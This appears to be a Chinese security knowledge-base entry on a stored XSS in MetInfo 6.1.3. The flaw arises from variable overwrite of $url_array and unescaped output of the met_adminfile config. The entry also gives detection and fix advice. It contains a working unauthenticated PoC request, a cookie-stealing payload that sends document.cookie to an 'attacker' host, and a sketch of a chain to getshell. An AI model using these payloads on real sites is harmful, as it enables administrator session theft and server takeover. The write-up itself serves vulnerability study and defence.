---
id: web-generic-xss-metinfo-var-overwrite-url-array-met-adminfile-stored-xss
title: MetInfo 6.1.3 变量覆盖 $url_array → login_check 写入 authcode 加密的 met_adminfile 配置 → 后台安全页未转义输出 value 的存储型 XSS 盗管理员 cookie
type: scenario
domain: web
path: web/generic/xss
technique: metinfo-var-overwrite-url-array-met-adminfile-authcode-stored-xss
tags:
- php
- metinfo
- cms
- xss
- stored-xss
- variable-overwrite
- variable-variables
- authcode
- admin
- cookie
cve: []
severity: high
confidence: high
affected_versions: 6.1.3
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1342
  verified_at: '2026-12-17T03:07:43+08:00'
  notes: 已对照原文与图 14-19 核对：common.inc.php 77-82 行 $$_key 变量变量覆盖、login_check.php 12-18 行 $turefile=$url_array[count($url_array)-2] 与 authcode ENCODE 写 met_adminfile（已按截图把变量名由 $sturefile 改为 $turefile）、common.class.php 120 行 DECODE、safe/admin/templates/index.php 72 行未转义 value 输出、127.0.0.1 alert(2) 弹窗均一致；EXP 与原文字符串一致；affected_versions 6.1.3 依据截图保留；未在本机复跑
url: /docs/web/generic/xss/web-generic-xss-metinfo-var-overwrite-url-array-met-adminfile-stored-xss/
draft: false
kb_aliases:
- MetInfo 存储型 XSS
- url_array 变量覆盖
- met_adminfile XSS
- authcode 配置注入 XSS
- 后台 XSS 盗 cookie
---

## 一句话结论

MetInfo 的 `/admin/include/common.inc.php` 用变量变量 `$$_key` 把 GET/POST/COOKIE 参数注册为全局变量（只 `unset` 了少数敏感名），攻击者无需登录请求 `/admin/login/login_check.php?url_array[]=…` 覆盖 `$url_array`，使 `$turefile=$url_array[count($url_array)-2]` 取到 XSS 载荷；`login_check.php` 用 `authcode($turefile,'ENCODE',$met_webkeys)` 把该值写入配置 `name='met_adminfile'`，管理员登录后 `common.class.php` 解密该配置、后台「安全与效率」模板 `app/system/safe/admin/templates/index.php` 把值原样输出到 `<input … value="{$_M['config']['met_adminfile']}" …>`，`" autofocus onfocus=alert(2)` 逃逸出属性触发存储型 XSS，可盗取管理员 Cookie 获取后台权限。

## 原理

- **变量覆盖（入口）**：`admin/include/common.inc.php` 第 77–82 行：

```php
foreach(array('_COOKIE','_POST','_GET') as $_request){
    foreach($$_request as $_key=>$_value){
        $_key{0} != '_' && $$_key = daddslashes($_value,0,0,1);
        $_M['form'][$_key]=daddslashes($_value,0,0,1);
    }
}
```

除少量 `unset` 的敏感键（`met_webkeys`、`metinfo_admin_name`、`met_cookie` 等）外，任意请求参数名都会创建/覆盖同名全局变量；`url_array[]=...` 于是可控。

- **login_check.php 写入**：`/admin/login/login_check.php` 首部 `require_once '../include/common.inc.php'`（即 admin/include/common.inc.php），随后：

```php
$turefile=$url_array[count($url_array)-2];
if($met_adminfile!=$turefile&&$adminmodify!=1){
    $met_adminfile=$turefile;
    $turefile=authcode($turefile,'ENCODE',$met_webkeys);
    $query="update $met_config set value='$turefile' where name='met_adminfile' and lang='metinfo'";
    $db->query($query);
}
```

传含 N 个元素的 `url_array`，`$url_array[N-2]` 即写入值；`authcode(...,'ENCODE',$met_webkeys)` 用站点 webkeys 加密（混淆，非签名校验），最终改写 `config` 表的 `met_adminfile`。这段逻辑在 `if($action=="login")` 分支之前，无需提供账号密码、不用登录，访问该 URL 即写库。

- **解密与未转义输出（XSS sink）**：管理员登录时 `app/system/include/class/common.class.php` 执行 `$_M['config']['met_adminfile'] = authcode($_M['config']['met_adminfile'],'DECODE',$_M['config']['met_webkeys']);` 还原攻击者字符串；后台模板 `app/system/safe/admin/templates/index.php` 第 72 行 `<input name="met_adminfile" type="text" value="{$_M['config']['met_adminfile']}" {$fileop} />` 未做 HTML 转义。
- **payload 构造**：用 `"` 闭合 `value="` 属性，注入 `autofocus onfocus=alert(2)`（autofocus 自动聚焦触发 onfocus）；尾部 `a=%0a%0ba=` 用换行等吸收模板剩余引号，使 HTML 合法。管理员打开「安全与效率」设置页即弹窗（原文截图 127.0.0.1 弹 alert(2)）。
- **php 链路**：由于 XSS 落在管理员会话下，可窃取后台 cookie → 进入后台 → 结合备份恢复的任意文件删除/上传解压等漏洞 getshell。

## 触发条件

- 目标 MetInfo 6.1.3（`app/system/safe/admin/templates/index.php` 存在该未转义输出，管理员启用「安全与效率」模块）。
- `common.inc.php` 的 `$$_key` 导入未修复，`url_array` 未被 unset，可被请求参数覆盖。
- 管理员会登录后台并打开「安全与效率」设置页（XSS 触发时机）。
- 原文 EXP 经 `daddslashes` 仍生效（实测 alert(2) 弹出）。

## 利用步骤

1. 构造 4 元素 `url_array`，把 payload 放在下标 `count-2`（=2）：
   `url_array[]=123&url_array[]=123&url_array[]=aa%22+autofocus+onfocus=alert(2)+a=%0a%0ba=&url_array[]=123`
   （URL 解码后 `$url_array[2]` = `aa" autofocus onfocus=alert(2) a=\n\na=`）。
2. 无需登录请求 `/admin/login/login_check.php?<上述参数>`（如 `http://127.0.0.1/<admin>/admin/login/login_check.php?...`）；`login_check.php` 将其 `authcode ENCODE` 后 `update` 到 `met_adminfile` 配置。
3. 管理员登录后台并打开「安全与效率」页 → 模板输出解密值 → 弹 `alert(2)`（原文复现）。
4. 把 payload 换成窃取 cookie（如 `onfocus=fetch('http://attacker/?c='+document.cookie)`）或后台操作 CSRF → 获得管理员会话。
5. 用后台权限结合 databack 文件操作漏洞 getshell（见关联卡）。

## PoC

```http
GET /<admin-dir>/admin/login/login_check.php?url_array[]=123&url_array[]=123&url_array[]=aa%22+autofocus+onfocus=alert(2)+a=%0a%0ba=&url_array[]=123 HTTP/1.1
Host: 127.0.0.1
```

说明：原文在不登录状态下访问该链接即可把载荷写入配置，管理员访问后台「安全与效率」页时弹出 `alert(2)`（截图为 127.0.0.1 弹窗）；未在本机复跑。

## 变体与关联

- **变体**：payload 换成 `" autofocus onfocus=eval(atob('…'))`、`"><script>…` 等（按模板上下文选逃逸方式）；`url_array` 元素个数可调，保证 `count-2` 落在 payload 上；也可尝试覆盖其它被 `$$_key` 注册的全局变量寻找别的 sink。
- **关联**：[[web-generic-auth-php-variable-variable-config-array-bypass]]（`$$key` 变量覆盖鉴权绕过）、[[web-php-var-overwrite-superglobal-key-cookie-isset-globals-bypass]]（PHP 变量变量注册黑名单绕过）、[[web-generic-xss-admin-session-csrf-file-upload-edit-rce]]（后台 XSS 借管理员会话进一步操作）。
- **同 CMS 关联**：[[web-php-metinfo-dodelete-zip-backslash-unlink-traversal]]、[[web-generic-file-upload-metinfo-databack-zip-validation-dounzip-traversal]]（拿到后台权限后的 getshell 链）。
- **边界**：`common.inc.php` 修复变量导入 / `url_array` 不再可控、模板对 `met_adminfile` 做 HTML 转义、管理员不访问该页面或模块未启用时，XSS 不触发。

## 检测与防御

- **修复**：不再用 `$$_key` 批量导入请求参数（至少把 `url_array` 等内部变量改为从 `$_SERVER` 重新计算并加入保护名单）；后台模板对 `{$_M['config']['met_adminfile']}` 做 `htmlspecialchars(..., ENT_QUOTES)`；写入 `met_adminfile` 前做目录名格式白名单校验。
- **检测**：`login_check.php` 请求中出现 `url_array[...]`、`autofocus`、`onfocus` 等特征；`config` 表 `met_adminfile` 值含异常字符/HTML；后台页面响应中出现可疑属性注入。
- **防御**：管理员 cookie 加 HttpOnly/SameSite；后台入口限制来源 IP；配置表变更审计告警。
